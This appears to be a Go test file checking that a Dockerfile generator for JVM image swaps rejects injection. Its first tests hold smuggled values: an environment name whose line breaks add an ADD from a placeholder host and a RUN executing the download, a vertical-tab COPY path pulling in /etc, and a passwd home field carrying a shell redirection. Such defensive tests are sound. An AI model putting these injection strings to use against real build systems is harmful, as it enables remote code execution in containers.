package jvmswap

import (
	"strings"
	"testing"
)

// R1: a name of the environment with a line break (and \v, which the
// Dockerfile parser takes as a blank) adds instructions to the Dockerfile.
func TestReviewEnvNameWithLineBreakAddsNoInstruction(t *testing.T) {
	env := []string{"X\v1\nADD\vhttp://example.invalid/s\v/s\nRUN\vsh</s\n#=v"}
	r, err := EnvPlan(env, "")
	if err != nil {
		return
	}
	text, err := Dockerfile(Spec{Base: "eclipse-temurin:21-jre", Original: "o:1", Copies: []string{"/app"}, Env: r.Keep})
	if err != nil {
		return
	}
	for _, l := range strings.Split(text, "\n") {
		if strings.HasPrefix(l, "ADD") || strings.HasPrefix(l, "RUN") {
			t.Errorf("an instruction came from the environment: %q in\n%s", l, text)
		}
	}
}

// R2: a WORKDIR with \v passes the blank check and splits the COPY line into
// more sources (here the /etc of the original over the /etc of the base).
func TestReviewWorkDirWithVerticalTabIsRefused(t *testing.T) {
	_, err := Dockerfile(Spec{Base: "b:1", Original: "o:1", Copies: []string{"/app\v/etc"}, WorkDir: "/app\v/etc"})
	if err == nil {
		t.Errorf("a value with \\v was written in the Dockerfile")
	}
}

// R3: the home of the user goes unquoted into the RUN line; a > in it is a
// shell redirection.
func TestReviewHomeWithShellRedirectionIsNotUsed(t *testing.T) {
	r, err := ResolveUser("app", "app:x:1000:1000::/h>/etc/hostname:/bin/sh\n", "app:x:1000:\n")
	if err != nil {
		return
	}
	if r.Create != nil && strings.ContainsAny(r.Create.Home, "<>()*?[]#~!{}") {
		t.Errorf("home %q goes into the RUN line", r.Create.Home)
	}
}

// R4: the base (eclipse-temurin) has ENTRYPOINT ["/__cacert_entrypoint.sh"];
// an original without an entrypoint must not get it.
func TestReviewNoEntrypointClearsTheEntrypointOfTheBase(t *testing.T) {
	text, err := Dockerfile(Spec{Base: "eclipse-temurin:21-jre", Original: "o:1", Copies: []string{"/app"}, Cmd: []string{"java", "-jar", "/app/a.jar"}})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(text, "\nENTRYPOINT []\n") {
		t.Errorf("the entrypoint of the base stays:\n%s", text)
	}
}

// R5: a path above JAVA_HOME copies the musl JVM of the original over the
// glibc JVM of the base (both /opt/java/openjdk for eclipse-temurin alpine).
func TestReviewAncestorOfJavaHomeIsNotCopied(t *testing.T) {
	for _, wd := range []string{"/opt", "/opt/java"} {
		take, _ := Candidates(wd, nil, nil, nil, "/opt/java/openjdk")
		for _, c := range take {
			if under("/opt/java/openjdk", c.Path) {
				t.Errorf("WORKDIR %s: %s is copied and holds JAVA_HOME", wd, c.Path)
			}
		}
	}
}
